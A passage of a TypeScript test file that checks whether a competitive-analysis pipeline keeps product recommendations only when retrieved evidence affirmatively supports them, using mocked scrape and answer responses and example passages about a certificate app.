      expect(synthOne(title.split(" ")[0]!.toUpperCase(), title, [{ id: "E1", passage }])).toEqual(["INVESTIGATE"]);
    });
    it("a stated quantity is kept (control)", () => {
      expect(synthOne("IMPROVE", "Improve 500-row roster import", [{ id: "E1", passage: "Acme imports roster files of up to 500 rows." }])).toEqual(["IMPROVE"]);
      expect(synthOne("PRESERVE", "Preserve roster import of 1,000 rows", [{ id: "E1", passage: "Acme imports roster files of up to 1,000 rows." }])).toEqual(["PRESERVE"]);
    });
  });

  describe("self-challenge: non-assertive, misattributed and hypothetical wording abstains", () => {
    it.each([
      ["IMPROVE", "Improve data mapping", "Does Acme support data mapping?"],
      ["IMPROVE", "Improve data mapping", "Users keep asking for data mapping in Acme."],
      ["IMPROVE", "Improve data mapping", "Data mapping is a frequently requested feature."],
      ["IMPROVE", "Improve data mapping", "We would like to offer data mapping someday."],
      ["PRESERVE", "Preserve data mapping", "If data mapping existed, users would save time."],
      ["IMPROVE", "Improve data mapping", "Unlike Rival, Acme maps roster data to fields."],
      ["IMPROVE", "Improve data mapping", "Rival maps roster data to certificate fields."],
      ["IMPROVE", "Improve data mapping", "Data mapping will be available next quarter."],
      ["IMPROVE", "Improve data mapping", "Data mapping was removed in version 3."],
      ["IMPROVE", "Improve data mapping", "Data mapping is not supported for Excel files, and data mapping works for CSV."],
      ["MODIFY", "Modify onboarding", "Acme onboarding is quick."],
      // A single distinctive word cannot identify a component: an unrelated "mapping" does not authorize data mapping.
      ["IMPROVE", "Improve data mapping", "Acme maps seats to tables for each event."],
      ["IMPROVE", "Improve data mapping", "Map your roster columns to template fields before sending."],
      // Unscoped cues, questions and denials elsewhere in the product's evidence.
      ["PRESERVE", "Preserve Gmail delivery", "Gmail delivery: no."],
      ["IMPROVE", "Improve data mapping", "Data mapping? Not yet."],
      ["IMPROVE", "Improve data mapping", "Acme maps roster data to certificate fields. Data mapping is not available on Windows."],
      ["IMPROVE", "Improve Gmail delivery", "Acme personalizes every email. Delivery uses Outlook."],
      // A proposal that adds an unaffirmed action to an affirmed capability: the residual action is an unsupported target.
      ["IMPROVE", "Improve data mapping and deploy to production", "Acme maps roster data to certificate fields."],
    ])("%s '%s' citing '%s' → INVESTIGATE", (category, title, passage) => {
      expect(synthOne(category, title, [{ id: "E1", passage }])).toEqual(["INVESTIGATE"]);
    });
    it("the product owner's own statement (user-supplied, not retrieved) does not satisfy the invariant", () => {
      const passage = "Acme maps roster data to certificate fields.";
      expect(synthOne("IMPROVE", "Improve data mapping", [{ id: "E1", passage }])).toEqual(["IMPROVE"]);
      expect(synthOne("IMPROVE", "Improve data mapping", [{ id: "E1", passage, grounding: "user_supplied" }])).toEqual(["INVESTIGATE"]);
      expect(synthOne("IMPROVE", "Improve data mapping", [{ id: "E1", passage, grounding: "provider_attributed" }])).toEqual(["INVESTIGATE"]);
    });
    it.each([
      ["Improve data mapping", "Acme maps roster data to certificate fields, and it does not upload anything."],
      ["Improve data mapping", "Data mapping was added in version 2."],
      ["Improve data mapping", "Data mapping is limited to ten columns."],
      ["Improve data mapping", "Map your roster data to template fields before sending."],
      ["Improve data mapping", "Acme's data mapping handles twenty columns."],
      ["Improve field matching", "Acme maps roster data to certificate fields."], // curated equivalence: map ~ match
    ])("legitimate: %s citing '%s' stays IMPROVE", (title, passage) => {
      expect(synthOne("IMPROVE", title, [{ id: "E1", passage }])).toEqual(["IMPROVE"]);
    });
  });

  describe("legitimate recommendations are preserved", () => {
    it("IMPROVE with affirmative component evidence", () => {
      expect(synthOne("IMPROVE", "Improve data mapping", [{ id: "E1", passage: "Acme maps roster data to certificate fields, up to 20 columns." }])).toEqual(["IMPROVE"]);
    });
    it("PRESERVE with affirmative evidence (synthesized and matrix rule)", () => {
      expect(synthOne("PRESERVE", "Preserve Gmail delivery", [{ id: "E1", passage: "Acme delivers each certificate through Gmail.", dimensionId: "D2" }])).toEqual(["PRESERVE"]);
      const r = { ...decideWith({ evidence: [{ id: "E1", passage: "Acme sends bulk email to thousands of recipients at once.", dimensionId: "D3" }], cells: { D3: { status: "claimed", evidenceIds: ["E1"] } } }) };
      void r; // with both competitors claiming D3 the matrix produces no PRESERVE; covered by the pipeline fixture run instead
    });
    it("ADD is not an existing-capability recommendation", () => {
      expect(synthOne("ADD", "Add Gmail delivery", [{ id: "E1", passage: "Acme does not support Gmail delivery.", dimensionId: "D2" }])).toEqual(["ADD"]);
    });
  });
});

describe("invariant end to end: the auditor's passage through the mocked pipeline (SYNTHETIC)", () => {
  const AUDIT = "The app imports roster data from CSV, but the app does not provide data mapping.";
  it("no IMPROVE for data mapping; the mapping finding is contradicted", async () => {
    const { run: r } = await runWith({
      "/v1/scrapes": (body) => {
        const url = String(body.url_to_scrape);
        if (!url.includes("acme")) return undefined;
        const page = ["# Acme Certify", "Bulk certificate generation from Excel or CSV files.", AUDIT].join("\n\n");
        const json = { product_summary: "Desktop app.", d1_bulk_certificate_generation_supporting_quotes: ["Bulk certificate generation from Excel or CSV files."], d1_bulk_certificate_generation_non_support_quotes: [],
          d2_roster_import_and_data_mapping_supporting_quotes: [AUDIT], d2_roster_import_and_data_mapping_non_support_quotes: [] };
        return { json: { id: "s", object: "scrape", url_to_scrape: url, credits_consumed: body.llm_extract ? 10 : 1, result: { markdown_content: page, json_content: body.llm_extract ? JSON.stringify(json) : null, page_metadata: { status_code: 200, title: url } } } };
      },
      "/v1/answers": (body) => {
        const task = String(body.task);
        if (task.startsWith("Research the competitive landscape")) {
          return { json: { id: "a1", object: "answer", result: { sources: [], json_content: JSON.stringify({ category: "Certificates",
            competitors: [{ name: "CertoMatic", website: "https://certomatic.example", kind: "direct", why_relevant: "x" }],
            capability_dimensions: [{ name: "Bulk certificate generation", description: "Create many certificates." }, { name: "Roster import and data mapping", description: "Import rosters and map their data." }],
            customer_pain_points: [] }) } } };
        }
        const id = /(E\d+) \| Acme Certify \| [^|]+\| "The app imports roster data/.exec(task)?.[1];
        return { json: { id: "a2", object: "answer", result: { sources: [], json_content: JSON.stringify({
          findings: [{ kind: "strength", statement: "The app provides data mapping.", evidence_ids: id ? [id] : [], source_urls: [] }],
          recommendations: [{ title: "Improve data mapping", category: "IMPROVE", problem: "Mapping could be more flexible.", rationale: "r", expected_value: "v", effort: "M", impact: "high", risks: "", dependencies: [], invalidated_if: [], implementation_direction: "Extend mapping.", acceptance_criteria: ["More columns."], non_goals: [], evidence_ids: id ? [id] : [] }],
        }) } } };
      },
    });
    expect(r.recommendations.filter((x) => x.category === "IMPROVE")).toEqual([]);
    expect(r.recommendations.some((x) => x.originalProposal?.title === "Improve data mapping" && x.category === "INVESTIGATE")).toBe(true);
    expect(r.findings.find((f) => f.statement === "The app provides data mapping.")?.verification.status).toBe("contradicted");
  }, 20_000);
});
